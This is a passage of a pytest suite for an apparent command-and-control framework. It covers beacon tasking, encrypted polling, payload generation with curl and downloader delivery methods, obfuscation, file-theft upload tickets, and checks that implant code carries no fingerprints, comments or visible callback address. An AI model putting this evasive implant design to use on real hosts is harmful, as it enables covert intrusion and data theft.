        ("orderstable_new", (now - timedelta(hours=1)).isoformat(), now.isoformat()),
    ]
    for beacon_id, first_seen, last_seen in records:
        runtime.store.write_json(f"beacons/{beacon_id}/beacon.json", {
            "id": beacon_id,
            "status": "online",
            "platform": "linux",
            "first_seen": first_seen,
            "last_seen": last_seen,
        })
    watched = {"orderstable_old", "orderstable_mid", "orderstable_new"}
    first_order = [item["id"] for item in runtime.list_beacons() if item["id"] in watched]
    assert first_order == ["orderstable_new", "orderstable_mid", "orderstable_old"]

    # Simulate a fresh heartbeat for the oldest discovered row. Its position
    # must not change because unlisted ordering is based on first_seen.
    runtime.store.write_json("beacons/orderstable_old/beacon.json", {
        "id": "orderstable_old",
        "status": "online",
        "platform": "linux",
        "first_seen": (now - timedelta(hours=3)).isoformat(),
        "last_seen": now.isoformat(),
    })
    second_order = [item["id"] for item in runtime.list_beacons() if item["id"] in watched]
    assert second_order == first_order



def test_task_lease_ack_and_redelivery(client):
    import time
    runtime = client.app.state.runtime
    beacon_id = "leasebeacon"
    runtime.store.write_json(f"beacons/{beacon_id}/beacon.json", {
        "id": beacon_id, "status": "online", "platform": "linux", "last_seen": now_iso(),
    })
    task = runtime.tasks.create_task(beacon_id, plugin="pwd", args={})
    first = runtime.tasks.claim_tasks(beacon_id, limit=1)
    assert [item["task_id"] for item in first] == [task["id"]]
    assert runtime.tasks.claim_tasks(beacon_id, limit=1) == []

    lease = runtime.tasks._leases[task["id"]]
    lease["expires_at"] = time.time() - 1
    redelivered = runtime.tasks.claim_tasks(beacon_id, limit=1)
    assert [item["task_id"] for item in redelivered] == [task["id"]]
    stored = runtime.store.read_json(f"tasks/{task['id']}/task.json")
    assert stored["delivery_count"] == 2

    ack = runtime.tasks.ack_tasks(beacon_id, [task["id"]])
    assert ack["count"] == 1
    assert task["id"] not in runtime.tasks._leases
    assert runtime.tasks.claim_tasks(beacon_id, limit=1) == []


def test_poll_request_cache_returns_same_task_batch(client):
    runtime = client.app.state.runtime
    token = "cache-token"
    key = derive_key("cache-secret")
    beacon_id = "cachebeacon"
    runtime.active_payloads[token] = {
        "id": "pl_cache_test",
        "token": token,
        "beacon_id": beacon_id,
        "key_b64": base64.b64encode(key).decode(),
        "replay_protection": False,
        "protocol": "udp",
    }
    runtime.store.write_json(f"beacons/{beacon_id}/beacon.json", {
        "id": beacon_id, "status": "online", "platform": "linux", "last_seen": now_iso(),
    })
    runtime.tasks.create_task(beacon_id, plugin="pwd", args={})
    runtime.tasks.create_task(beacon_id, plugin="whoami", args={})
    inner = {
        "kind": "poll",
        "request_id": "req-cache-test",
        "protocol": "udp",
        "beacon": {"id": beacon_id, "hostname": "cache", "platform": "linux", "username": "test"},
        "results": [],
        "task_ack": [],
        "heartbeat": {"current": 2, "fast_interval": 2, "slow_interval": 15},
    }
    sealed = seal(key, __import__("json").dumps(inner).encode(), b"channel-in")
    request = {"payload_token": token, "data": base64.b64encode(sealed).decode()}
    first = runtime.transport_poll(request)
    second = runtime.transport_poll(request)
    assert first == second
    import json
    first_inner = json.loads(open_seal(key, base64.b64decode(first["data"]), b"channel-out"))
    second_inner = json.loads(open_seal(key, base64.b64decode(second["data"]), b"channel-out"))
    assert first_inner["request_id"] == "req-cache-test"
    assert [item["task_id"] for item in first_inner["tasks"]] == [item["task_id"] for item in second_inner["tasks"]]
    assert len(first_inner["tasks"]) == 2


def test_udp_fragment_packets_fit_mtu_and_roundtrip():
    import json
    import zlib
    from transport_plugins.udp import _fragment_payload
    raw = ("payload-" * 400).encode()
    packets = _fragment_payload(raw, "resp", "mid-test")
    assert all(len(packet) <= 1200 for packet in packets)
    chunks = {}
    for packet in packets:
        item = json.loads(packet)
        chunk = base64.b64decode(item["d"])
        assert item["c"] == f"{zlib.crc32(chunk) & 0xffffffff:08x}"
        chunks[item["i"]] = chunk
    assert b"".join(chunks[i] for i in range(len(chunks))) == raw


def test_onboarding_rules_are_encrypted_and_dynamic(client):
    runtime = client.app.state.runtime
    manager = runtime.onboarding
    rules = manager.list_rules()
    assert rules == []
    added = manager.add_rule({
        "name": "temporary onboarding rule",
        "type": "ip_allow",
        "pattern": r"^127\.0\.0\.1$",
        "enabled": True,
    })
    assert any(item["id"] == added["id"] for item in manager.list_rules())
    updated = manager.update_rule(added["id"], {"name": "updated onboarding rule", "enabled": False})
    assert updated["name"] == "updated onboarding rule"
    manager.delete_rule(added["id"])
    assert all(item["id"] != added["id"] for item in manager.list_rules())
    encrypted = manager.store.path.read_bytes()
    assert b"updated onboarding rule" not in encrypted
    assert b"temporary onboarding rule" not in encrypted


def test_onboarding_stage2_token_must_be_registered(client):
    runtime = client.app.state.runtime
    token = "stage2-not-registered"
    runtime.active_payloads[token] = {
        "id": "pl_stage2_test",
        "token": token,
        "beacon_id": "stage2beacon",
        "_onboarding_instance": True,
    }
    try:
        runtime._payload_for_token(token)
    except Exception as exc:
        assert "not registered" in str(exc)
    else:
        raise AssertionError("unregistered onboarding token was accepted")

    runtime.onboarding.store.update(lambda data: data.setdefault("registrations", {}).__setitem__("reg_gate", {
        "registration_id": "reg_gate",
        "instance_token": token,
        "beacon_id": "stage2beacon",
        "status": "online",
    }))
    assert runtime._payload_for_token(token)["beacon_id"] == "stage2beacon"


def test_onboarding_split_plugins_compose_one_probe(client):
    manager = client.app.state.runtime.onboarding
    plugins = [meta.get("name") for meta in client.app.state.runtime.plugins.list("server") if meta.get("manifest", {}).get("onboarding")]
    assert "onboard_ip" in plugins
    assert "onboard_cpu" in plugins
    assert "onboard_ip" in plugins
    assert manager._rules() == []
    probe_rules = [
        {"id": "cpu-test", "name": "cpu", "plugin": "onboard_cpu", "allow_pattern": "", "deny_pattern": "", "threshold_operator": ">=", "threshold_value": 2, "enabled": True},
        {"id": "mem-test", "name": "memory", "plugin": "onboard_memory", "allow_pattern": "", "deny_pattern": "", "threshold_operator": ">=", "threshold_value": 1024, "enabled": True},
    ]
    probe = manager._probe_code_for_rules(probe_rules)
    assert "def probe_onboard_cpu" in probe["code"]
    assert "__run_validation_probes" in probe["code"]
    assert len(probe["probes"]) == len({rule["plugin"] for rule in probe_rules})
    result = manager._evaluate_rules([
        {"id": "ip-test", "name": "ip", "plugin": "onboard_ip", "allow_pattern": "^192\\.168\\.", "deny_pattern": "^10\\.", "enabled": True},
    ], {}, "192.168.1.10")
    assert result["ok"] is True
    assert result["checks"][0]["plugin"] == "onboard_ip"


def test_local_web_backend_requires_path_token(tmp_path):
    from fastapi.testclient import TestClient
    from clients.web_backend import create_local_app

    cfg = tmp_path / "web.json"
    cfg.write_text('{"server":"http://127.0.0.1:18080","token":"local-secret"}', encoding="utf-8")
    app = create_local_app("http://127.0.0.1:18080", "local-secret", str(cfg), web_gate_token="gate-token")
    web = TestClient(app)
    for path in ("/", "/wrong/", "/api/config", "/gate-tokenx/api/config"):
        response = web.get(path, follow_redirects=False)
        assert response.status_code == 401
        assert response.content == b""
    assert web.get("/gate-token/api/config").json() == {"server": "http://127.0.0.1:18080"}
    assert web.get("/api/config", headers={"referer": "http://127.0.0.1:61323/gate-token/"}).status_code == 200


def test_registration_payload_exposes_all_delivery_methods(client):
    headers = {"Authorization": "Bearer test-token"}
    listener = client.post("/api/action", headers=headers, json={"action": "listener.create", "args": {"protocol": "tcp", "host": "127.0.0.1", "port": 19061, "public_host": "127.0.0.1"}})
    assert listener.status_code == 200
    listener_id = listener.json()["data"]["id"]
    response = client.post("/api/action", headers=headers, json={"action": "payload.generate_registration", "args": {"listener_id": listener_id, "name": "registration-delivery", "max_instances": 2, "fast_interval": 5, "slow_interval": 30, "finish_delay": 5, "jitter": 0.2, "max_concurrent_tasks": 8}})
    assert response.status_code == 200
    record = response.json()["data"]
    assert set(record["methods"]) == {"direct_echo", "short_downloader", "curl"}
    assert all(record["methods"][name] for name in ("direct_echo", "short_downloader", "curl"))
    obfuscated = client.post("/api/action", headers=headers, json={"action": "payload.obfuscate", "args": {"payload_id": record["id"], "method": "short_downloader", "enabled": True}})
    assert obfuscated.status_code == 200
    data = obfuscated.json()["data"]
    assert data["obfuscated_methods"]["short_downloader"] is True
    assert data["methods"]["short_downloader"] != record["methods"]["short_downloader"]


def test_proxy_credentials_are_configurable_and_required(client):
    runtime = client.app.state.runtime
    proxy = runtime.proxy
    proxy.configure(port=19088, username="test-user", password="test-password")
    assert proxy.info()["username"] == "test-user"
    assert proxy.info()["password"] == "test-password"
    assert proxy.check_credentials("test-user", "test-password") == (True, "")
    assert proxy.check_credentials("test-user:beacon-1", "test-password") == (True, "beacon-1")
    assert proxy.check_credentials("wrong-user", "test-password")[0] is False
    assert proxy.check_credentials("test-user", "wrong-pass")[0] is False
    headers = {"Authorization": "Bearer test-token"}
    started = client.post("/api/action", headers=headers, json={"action": "proxy.start", "args": {"port": 19088, "username": "test-user", "password": "test-password"}})
    assert started.status_code == 200
    data = started.json()["data"]
    assert data["username"] == "test-user"
    assert data["password"] == "test-password"
    stopped = client.post("/api/action", headers=headers, json={"action": "proxy.stop", "args": {}})
    assert stopped.status_code == 200


def test_protocol_transport_is_injected_per_payload(client):
    runtime = client.app.state.runtime
    manager = runtime.onboarding
    bootstrap = manager._bootstrap_source({"protocol": "udp"})
    assert "pyexec" not in bootstrap.lower()
    assert "generated implants" not in bootstrap.lower()
    assert "_onboard_udp" in bootstrap
    assert "_ONBOARD_TRANSPORTS" in bootstrap
    assert "_onboard_udp" in bootstrap
    assert "_onboard_tcp" not in bootstrap
    assert "_onboard_http" not in bootstrap
    assert "_onboard_dns" not in bootstrap

    headers = {"Authorization": "Bearer test-token"}
    listener = client.post("/api/action", headers=headers, json={"action": "listener.create", "args": {"protocol": "tcp", "host": "127.0.0.1", "port": 19063, "public_host": "127.0.0.1"}})
    listener_id = listener.json()["data"]["id"]
    from server_core.payload_builder import PayloadBuilder
    payload = PayloadBuilder(runtime).generate(listener_id=listener_id, name="transport-scope")
    source = runtime.active_payloads[payload["token"]]["_source"]
    assert "pyexec" not in source.lower()
    assert "generated implants" not in source.lower()
    assert "CONFIG = {" not in source
    assert "127.0.0.1" not in source
    assert "19063" not in source
    assert "_EncryptedConfig" in source
    assert '_transport_tcp' in source
    assert '_transport_udp' not in source
    assert '_transport_http' not in source
    assert '_transport_dns' not in source


def test_delivered_plugin_sources_have_no_product_fingerprint(client):
    from pathlib import Path
    root = Path(__file__).resolve().parent.parent
    for path in sorted((root / "implant_plugins").rglob("*.py")):
        assert "pyexec" not in path.read_text(encoding="utf-8").lower(), path
    runtime = client.app.state.runtime
    for meta in runtime.plugins.list("server"):
        manifest = meta.get("manifest") or {}
        if not manifest.get("onboarding"):
            continue
        module = runtime.plugins.load_module("server", meta["name"])
        code = module.probe_code() if callable(getattr(module, "probe_code", None)) else ""
        assert "pyexec" not in str(code).lower(), meta["name"]


def test_sanitizer_removes_comments_and_docstrings_but_preserves_strings():
    from server_core.code_sanitizer import strip_comments
    source = '''"""module docstring"""
# module comment
value = "keep # inside"
triple = '"""string value"""'
assigned = """assigned triple
value"""
"""standalone triple string"""
def func():
    """function docstring"""
    return "keep # in return"
'''
    result = strip_comments(source)
    sanitized = result.source
    assert "module docstring" not in sanitized
    assert "module comment" not in sanitized
    assert "standalone triple string" in sanitized
    assert "function docstring" not in sanitized
    assert 'keep # inside' in sanitized
    assert '"""string value"""' in sanitized
    assert 'assigned triple' in sanitized
    assert 'keep # in return' in sanitized
    assert result.removed_tokens >= 3


def test_all_delivered_code_is_comment_and_docstring_clean(client):
    import ast
    import io
    import tokenize
    from pathlib import Path
    from server_core.code_sanitizer import strip_comments

    def assert_clean(source: str):
        tokens = list(tokenize.generate_tokens(io.StringIO(source).readline))
        assert not [tok for tok in tokens if tok.type == tokenize.COMMENT]
        tree = ast.parse(source)
        for node in ast.walk(tree):
            if isinstance(node, ast.Expr) and isinstance(node.value, ast.Constant) and isinstance(node.value.value, str):
                raise AssertionError("standalone string/docstring remains")

    runtime = client.app.state.runtime
    manager = runtime.onboarding
    assert_clean(manager._bootstrap_source({"protocol": "tcp"}))
    probe = manager._probe_code_for_rules([
        {"id": "cpu", "name": "cpu", "plugin": "onboard_cpu", "allow_pattern": "", "deny_pattern": "", "threshold_operator": ">=", "threshold_value": 2, "enabled": True},
    ])
    assert_clean(probe["code"])
    root = Path(__file__).resolve().parent.parent
    for path in sorted((root / "implant_plugins").rglob("*.py")):
        assert_clean(strip_comments(path.read_text(encoding="utf-8"), filename=str(path)).source)


def test_file_transfer_store_and_61325_routes(tmp_path):
    from fastapi.testclient import TestClient
    from server_core.file_manager import FileTransferStore
    from server_core.payload_server import create_payload_app

    store = FileTransferStore(tmp_path)
    ticket = store.create_ticket(direction="upload", beacon_id="beacon-test", source_ip="127.0.0.1", allowed_ips=["*"], max_bytes=1024)
    assert len(ticket["token"]) == 10
    assert len(ticket["url_path"].split("/u/")[1].rstrip("/")) == 10
    enable_test_data_plane(tmp_path)
    app = create_payload_app(tmp_path)
    web = TestClient(app, base_url="http://127.0.0.1")
    uploaded = web.put(ticket["url_path"], headers={"X-File-Name": "collected.bin"}, content=b"file-transfer-test-data")
    assert uploaded.status_code == 200
    artifacts = store.list_artifacts()
    assert artifacts and artifacts[0]["name"] == "collected.bin"
    assert artifacts[0]["storage_filename"] == "collected.bin.file"
    assert len(artifacts[0]["storage_folder"]) == 10
    artifact = artifacts[0]
    download = store.create_ticket(
        direction="download",
        beacon_id="beacon-test",
        source_ip="127.0.0.1",
        allowed_ips=["*"],
    )
    assert download["url_path"].startswith("/d/")
    download_url = download["url_path"] + f'{artifact["storage_folder"]}/{artifact["storage_filename"]}'
    response = web.get(download_url)
    assert response.status_code == 200
    assert response.content == b"file-transfer-test-data"
    for bad in ("/", "/health", "/u/not-a-token/", "/d/not-a-token/x/y.file"):
        response = web.get(bad)
        assert response.status_code == 401
        assert response.content == b""

    limited = store.create_ticket(direction="upload", allowed_ips=["*"], max_uses=2, ttl_seconds=600)
    for index in range(2):
        response = web.put(limited["url_path"], headers={"X-File-Name": f"limited-{index}.bin"}, content=b"x")
        assert response.status_code == 200
    response = web.put(limited["url_path"], headers={"X-File-Name": "limited-final.bin"}, content=b"x")
    assert response.status_code == 401
    assert response.content == b""
    limited_record = next(item for item in store.list_tickets() if item["id"] == limited["ticket_id"])
    assert limited_record["used_count"] == 2
    assert limited_record["max_uses"] == 2
    assert limited_record["invalid"] is True

    unlimited = store.create_ticket(direction="upload", allowed_ips=["*"], max_uses=0, ttl_seconds=30)
    assert unlimited["expires_at"] > 0
    for index in range(3):
        response = web.put(unlimited["url_path"], headers={"X-File-Name": f"unlimited-{index}.bin"}, content=b"x")
        assert response.status_code == 200

    permanent = store.create_ticket(direction="upload", allowed_ips=["*"], max_uses=0, ttl_seconds=0)
    assert permanent["expires_at"] == 0
    for index in range(2):
        response = web.put(permanent["url_path"], headers={"X-File-Name": f"permanent-{index}.bin"}, content=b"x")
        assert response.status_code == 200


def test_onboarding_dns_source_uses_shared_transport_dispatcher():
    from server_core.onboarding_transports import get_onboarding_transport_source
    source = get_onboarding_transport_source("dns")
    assert "_onboard_dns" in source
    assert 'def _transport_request' not in source
    assert "_http_request(outer)" not in source
    assert "def _encode_dns_name" in source

def test_artifact_ids_cannot_escape_artifact_storage(tmp_path):
    import pytest
    from server_core.file_manager import FileTransferStore

    store = FileTransferStore(tmp_path)
    assert store.valid_artifact_id("file_" + "a" * 32) is True
    for bad in ("../../data/config", "/tmp/anything", "file_xxx/../x", "file_" + "a" * 31):
        assert store.valid_artifact_id(bad) is False
        assert store.artifact_record(bad) is None
        assert store.delete_artifact(bad) is False
        with pytest.raises(ValueError):
            store.artifact_path(bad)

    temp = store.new_temp_path("artifact-test")
    temp.write_bytes(b"artifact-data")
    artifact = store.create_artifact_from_temp(
        temp, name="artifact-test.txt", size=13,
        sha256="0" * 64, source="test",
    )
    assert store.artifact_record(artifact["artifact_id"])["name"] == "artifact-test.txt"
    resolved = store.artifact_path(artifact["artifact_id"]).resolve()
    assert resolved.is_relative_to(store.blobs_dir.resolve())
    assert store.delete_artifact(artifact["artifact_id"]) is True


def test_payload_responses_do_not_expose_dh_private(client):
    headers = {"Authorization": "Bearer test-token"}
    listener = client.post("/api/action", headers=headers, json={
        "action": "listener.create",
        "args": {"protocol": "udp", "host": "127.0.0.1", "port": 19077, "public_host": "127.0.0.1"},
    }).json()["data"]
    payload = client.post("/api/action", headers=headers, json={
        "action": "payload.generate",
        "args": {"listener_id": listener["id"], "name": "private-field-test"},
    }).json()["data"]
    assert "dh_private" not in payload
    assert "dh_server_pub" in payload
    updated = client.post("/api/action", headers=headers, json={
        "action": "payload.obfuscate",
        "args": {"payload_id": payload["id"], "method": "direct_echo", "enabled": True},
    })
    assert updated.status_code == 200
    assert "dh_private" not in updated.json()["data"]

def test_file_store_permissions_and_event_redaction(tmp_path):
    import os
    import time
    from server_core.file_store import FileStore

    store = FileStore(tmp_path)
    assert (tmp_path.stat().st_mode & 0o777) == 0o700
    store.write_json("config.json", {"approval_mode": "per_action"})
    config_path = tmp_path / "config.json"
    assert (config_path.stat().st_mode & 0o777) == 0o600
    secret = "do-not-log-this-source"
    event = store.event("action.completed", {
        "action": "script.run",
        "args": {"source": secret, "content": secret, "nested": {"password": secret}},
    })
    data = (tmp_path / "events" / f"{time.strftime('%Y-%m-%d')}.jsonl").read_text(encoding="utf-8")
    assert secret not in data
    assert "redacted" in data
    assert event["payload"]["action"] == "script.run"

def test_payload_upgrade_token_cannot_escape_active_payloads(client):
    from server_core.runtime import RuntimeErrorBase

    runtime = client.app.state.runtime
    old_token = "A" * 24
    payload = {"id": "pl_upgrade_test", "token": old_token, "beacon_id": "beacon_upgrade"}
    runtime.active_payloads[old_token] = payload
    runtime._apply_payload_upgrade(payload, {"token": "../../evil"})
    assert payload["token"] == old_token
    assert runtime.active_payloads[old_token] is payload
    assert not (runtime.settings.runtime_dir.parent / "evil.json").exists()
    try:
        runtime._persist_active_payload("../../evil", payload, "")
    except RuntimeErrorBase:
        pass
    else:
        raise AssertionError("invalid payload token must be rejected")

    new_token = "B" * 24
    runtime._apply_payload_upgrade(payload, {"token": new_token})
    assert runtime.active_payloads[new_token]["token"] == new_token
    assert (runtime.settings.runtime_dir / "active_payloads" / f"{new_token}.json").is_file()

def test_task_result_is_bound_to_owning_beacon(client):
    import pytest
    from server_core.file_store import now_iso
    from server_core.task_engine import TaskError

    runtime = client.app.state.runtime
    for beacon_id in ("owner-beacon", "other-beacon"):
        runtime.store.write_json(f"beacons/{beacon_id}/beacon.json", {
            "id": beacon_id, "status": "online", "platform": "linux", "last_seen": now_iso(),
        })
    task = runtime.tasks.create_task("owner-beacon", plugin="pwd", args={})
    claimed = runtime.tasks.claim_tasks("owner-beacon")
    assert claimed and claimed[0]["task_id"] == task["id"]
    with pytest.raises(TaskError):
        runtime.tasks.record_result(task["id"], output="PWNED", beacon_id="other-beacon")
    result = runtime.tasks.record_result(task["id"], output="owner-result", beacon_id="owner-beacon")
    assert result["status"] == "succeeded"
    with pytest.raises(TaskError):
        runtime.tasks.record_result(task["id"], output="overwrite", beacon_id="owner-beacon")

def test_one_time_upload_ticket_is_atomic_under_concurrency(tmp_path):
    from concurrent.futures import ThreadPoolExecutor
    from fastapi.testclient import TestClient
    from server_core.file_manager import FileTransferStore
    from server_core.payload_server import create_payload_app

    store = FileTransferStore(tmp_path)
    ticket = store.create_ticket(direction="upload", source_ip="127.0.0.1", allowed_ips=["*"], max_uses=1)
    enable_test_data_plane(tmp_path)
    web = TestClient(create_payload_app(tmp_path), base_url="http://127.0.0.1")
    def upload(index):
        return web.put(ticket["url_path"], headers={"X-File-Name": f"race-{index}.bin"}, content=b"x").status_code
    with ThreadPoolExecutor(max_workers=2) as pool:
        statuses = list(pool.map(upload, (1, 2)))
    assert sorted(statuses) == [200, 401]
    assert len(store.list_artifacts()) == 1
    record = next(item for item in store.list_tickets() if item["id"] == ticket["ticket_id"])
    assert record["used_count"] == 1
    assert record["reserved_count"] == 0
    assert record["invalid"] is True


def test_download_ticket_max_bytes_is_enforced_and_not_consumed(tmp_path):
    from fastapi.testclient import TestClient
    from server_core.file_manager import FileTransferStore
    from server_core.payload_server import create_payload_app

    store = FileTransferStore(tmp_path)
    temp = store.new_temp_path("maxbytes-test")
    temp.write_bytes(b"x" * 5000)
    artifact = store.create_artifact_from_temp(temp, name="large.bin", size=5000, sha256="0" * 64, source="test")
    ticket = store.create_ticket(
        direction="download", allowed_ips=["*"], max_bytes=1, max_uses=1,
    )
    enable_test_data_plane(tmp_path)
    web = TestClient(create_payload_app(tmp_path), base_url="http://127.0.0.1", client=("127.0.0.1", 50000))
    response = web.get(f"{ticket['url_path']}{artifact['storage_folder']}/{artifact['storage_filename']}")
    assert response.status_code == 401
    assert response.content == b""
    record = next(item for item in store.list_tickets() if item["id"] == ticket["ticket_id"])
    assert record["used_count"] == 0
    assert record["reserved_count"] == 0
    assert record["invalid"] is False

def test_dispatched_tasks_are_failed_after_server_restart(client):
    from server_core.file_store import now_iso
    from server_core.task_engine import TaskEngine

    runtime = client.app.state.runtime
    runtime.store.write_json("beacons/recover-beacon/beacon.json", {
        "id": "recover-beacon", "status": "online", "platform": "linux", "last_seen": now_iso(),
    })
    task = runtime.tasks.create_task("recover-beacon", plugin="pwd", args={})
    claimed = runtime.tasks.claim_tasks("recover-beacon")
    assert claimed and claimed[0]["task_id"] == task["id"]
    recovered = TaskEngine(runtime.store, runtime.pipeline)
    record = recovered.get_task(task["id"])
    assert record["status"] == "failed"
    assert "restarted" in record["error"]
    assert record["lease_until"] is None

def test_cancel_queued_is_immediate_and_dispatch_cancel_is_idempotent(client):
    from server_core.file_store import now_iso

    runtime = client.app.state.runtime
    runtime.store.write_json("beacons/cancelstate/beacon.json", {
        "id": "cancelstate", "status": "online", "platform": "linux", "last_seen": now_iso(),
    })
    queued = runtime.tasks.create_task("cancelstate", plugin="pwd", args={})
    cancelled = runtime.tasks.cancel_task(queued["id"])
    assert cancelled["queued"] is True
    assert runtime.tasks.get_task(queued["id"])["status"] == "cancelled"
    all_tasks = runtime.tasks.list_tasks(limit=100)
    assert not any(task.get("plugin") == "control.cancel_task" for task in all_tasks)

    dispatched = runtime.tasks.create_task("cancelstate", plugin="pwd", args={})
    claimed = runtime.tasks.claim_tasks("cancelstate")
    assert claimed and claimed[0]["task_id"] == dispatched["id"]
    first = runtime.tasks.cancel_task(dispatched["id"])
    assert first["idempotent"] is False
    second = runtime.tasks.cancel_task(dispatched["id"])
    assert second["idempotent"] is True
    controls = [task for task in runtime.tasks.list_tasks(limit=100) if task.get("plugin") == "control.cancel_task"]
    assert len(controls) == 1

def test_result_data_error_marks_task_failed(client):
    from server_core.file_store import now_iso

    runtime = client.app.state.runtime
    runtime.store.write_json("beacons/errorbeacon/beacon.json", {
        "id": "errorbeacon", "status": "online", "platform": "linux", "last_seen": now_iso(),
    })
    task = runtime.tasks.create_task("errorbeacon", plugin="pwd", args={})
    result = runtime.tasks.record_result(task["id"], output="", data={"error": "plugin failed"})
    assert result["status"] == "failed"
    assert result["error"] == "plugin failed"
    assert runtime.tasks.get_task(task["id"])["status"] == "failed"


def test_approval_terminal_state_and_approver_recorded(client):
    human = {"Authorization": "Bearer test-token"}
    ai = {"Authorization": "Bearer test-ai-token"}
    runtime = client.app.state.runtime
    runtime.store.write_json("beacons/approvalcas/beacon.json", {
        "id": "approvalcas", "status": "online", "platform": "linux", "last_seen": now_iso(),
    })
    created = client.post("/api/action", headers=ai, json={
        "action": "task.create",
        "args": {"beacon_id": "approvalcas", "plugin": "pwd", "args": {}},
        "note": "approval CAS test",
    }).json()
    approval_id = created["approval"]["id"]
    approved = client.post("/api/action", headers=human, json={"action": "approval.approve", "args": {"approval_id": approval_id}}).json()
    assert approved["status"] == "ok"
    record = approved["data"]
    assert record["approved_by"] == "human"
    rejected = client.post("/api/action", headers=human, json={"action": "approval.reject", "args": {"approval_id": approval_id}}).json()
    assert rejected["status"] == "ok"
    assert rejected["data"]["status"] == "approved"


def test_payload_revoke_and_ttl(client):
    headers = {"Authorization": "Bearer test-token"}
    listener = client.post("/api/action", headers=headers, json={
        "action": "listener.create",
        "args": {"protocol": "udp", "host": "127.0.0.1", "port": 19079, "public_host": "127.0.0.1"},
    }).json()["data"]
    payload = client.post("/api/action", headers=headers, json={
        "action": "payload.generate",
        "args": {"listener_id": listener["id"], "ttl_seconds": 60},
    }).json()["data"]
    assert payload["expires_at"] > 0
    listed = client.post("/api/action", headers=headers, json={"action": "payload.list", "args": {}}).json()["data"]
    assert any(item["id"] == payload["id"] for item in listed)
    revoked = client.post("/api/action", headers=headers, json={"action": "payload.revoke", "args": {"payload_id": payload["id"]}}).json()
    assert revoked["data"]["revoked"] is True
    listed = client.post("/api/action", headers=headers, json={"action": "payload.list", "args": {}}).json()["data"]
    assert not any(item["id"] == payload["id"] for item in listed)


def test_chunked_upload_assembles_artifact(client):
    headers = {"Authorization": "Bearer test-token", "X-File-Name": "chunked.bin", "X-Upload-Id": "uploadtest123", "X-Chunk-Total": "2"}
    first = client.post("/api/file-manager/upload-chunk", headers={**headers, "X-Chunk-Index": "0"}, content=b"hello ")
    assert first.status_code == 200
    assert first.json()["complete"] is False
    second = client.post("/api/file-manager/upload-chunk", headers={**headers, "X-Chunk-Index": "1"}, content=b"world")
    assert second.status_code == 200
    assert second.json()["complete"] is True
    artifact = second.json()["artifact"]
    assert artifact["size"] == 11
    assert artifact["name"] == "chunked.bin"


def test_implant_poll_rejects_oversized_body(client):
    response = client.post("/api/implant/poll", content=b"x", headers={"Content-Type": "application/json", "Content-Length": str(64 * 1024 * 1024 + 1)})
    assert response.status_code == 413


def test_sanitizer_preserves_executable_bare_string_blocks():
    from server_core.code_sanitizer import strip_comments
    for source in (
        'if True:\n    "standalone"\nprint("ok")\n',
        'try:\n    "standalone"\nexcept Exception:\n    pass\n',
        'def f():\n    "only docstring"\n',
    ):
        result = strip_comments(source)
        compile(result.source, "<test>", "exec")

def test_small_browser_upload_works(client):
    response = client.post(
        "/api/file-manager/upload",
        headers={"Authorization": "Bearer test-token", "X-File-Name": "small.txt"},
        content=b"small",
    )
    assert response.status_code == 200
    assert response.json()["size"] == 5


def test_file_upload_returns_real_artifact_id(client):
    import base64
    from server_core.file_store import now_iso
    runtime = client.app.state.runtime
    runtime.store.write_json("beacons/uploadbeacon/beacon.json", {
        "id": "uploadbeacon", "status": "online", "platform": "linux", "last_seen": now_iso(),
    })
    response = client.post("/api/action", headers={"Authorization": "Bearer test-token"}, json={
        "action": "file.upload",
        "args": {"beacon_id": "uploadbeacon", "path": "/tmp/upload.bin", "content_b64": base64.b64encode(b"artifact-data").decode(), "name": "upload.bin"},
    }).json()
    assert response["status"] == "ok"
    artifact_id = response["data"]["artifact_id"]
    assert artifact_id.startswith("file_")
    shown = client.post("/api/action", headers={"Authorization": "Bearer test-token"}, json={"action": "file.artifact.show", "args": {"artifact_id": artifact_id}}).json()
    assert shown["status"] == "ok"
    assert shown["data"]["size"] == 13


def test_ai_ticket_list_hides_bearer_url(client):
    human = {"Authorization": "Bearer test-token"}
    ai = {"Authorization": "Bearer test-ai-token"}
    created = client.post("/api/action", headers=human, json={"action": "file.ticket.create", "args": {"direction": "upload", "allowed_ips": ["127.0.0.1/32"]}}).json()["data"]
    human_rows = client.post("/api/action", headers=human, json={"action": "file.ticket.list", "args": {}}).json()["data"]
    ai_rows = client.post("/api/action", headers=ai, json={"action": "file.ticket.list", "args": {}}).json()["data"]
    assert any(row.get("url_path") for row in human_rows if row.get("id") == created["ticket_id"])
    assert not any(row.get("url_path") or row.get("url") for row in ai_rows if row.get("id") == created["ticket_id"])


def test_ai_onboarding_list_hides_registration_tokens(client):
    human = {"Authorization": "Bearer test-token"}
    ai = {"Authorization": "Bearer test-ai-token"}
    runtime = client.app.state.runtime
    runtime.onboarding.store.update(lambda data: data.setdefault("registrations", {}).__setitem__("reg_redact", {
        "registration_id": "reg_redact", "deployment_id": "dep_redact", "status": "online",
        "instance_token": "SECRET_INSTANCE_TOKEN", "client_pub": "123", "probes": {"a": "b"},
        "beacon_id": "beacon_redact", "client_ip": "127.0.0.1", "created_at": now_iso(),
    }))
    human_rows = client.post("/api/action", headers=human, json={"action": "onboard.registrations.list", "args": {}}).json()["data"]
    ai_rows = client.post("/api/action", headers=ai, json={"action": "onboard.registrations.list", "args": {}}).json()["data"]
    assert any(row.get("registration_id") == "reg_redact" for row in human_rows)
    assert not any(row.get("registration_id") == "reg_redact" for row in ai_rows)
    assert all("instance_token" not in row for row in ai_rows)


def test_poll_client_ip_is_taken_from_connection(client, monkeypatch):
    runtime = client.app.state.runtime
    captured = {}
    monkeypatch.setattr(runtime, "transport_poll", lambda body: captured.update(body) or {"ok": True})
    response = client.post("/api/implant/poll", json={"kind": "x", "_client_ip": "203.0.113.9"})
    assert response.status_code == 200
    assert captured["_client_ip"] == "127.0.0.1"


def test_payload_rotate_updates_download_url_and_methods(client):
    headers = {"Authorization": "Bearer test-token"}
    listener = client.post("/api/action", headers=headers, json={"action": "listener.create", "args": {"protocol": "udp", "host": "127.0.0.1", "port": 19080, "public_host": "127.0.0.1"}}).json()["data"]
    payload = client.post("/api/action", headers=headers, json={"action": "payload.generate", "args": {"listener_id": listener["id"]}}).json()["data"]
    old_token = payload["token"]
    rotated = client.post("/api/action", headers=headers, json={"action": "payload.rotate", "args": {"payload_id": payload["id"]}}).json()["data"]
    assert rotated["token"] != old_token
    assert rotated["token"] in rotated["download_url"]
    assert all(old_token not in command for command in rotated["methods"].values())

def test_oversized_upload_does_not_leave_ticket_reservation(tmp_path):
    from fastapi.testclient import TestClient
    from server_core.file_manager import FileTransferStore
    from server_core.payload_server import create_payload_app

    store = FileTransferStore(tmp_path)
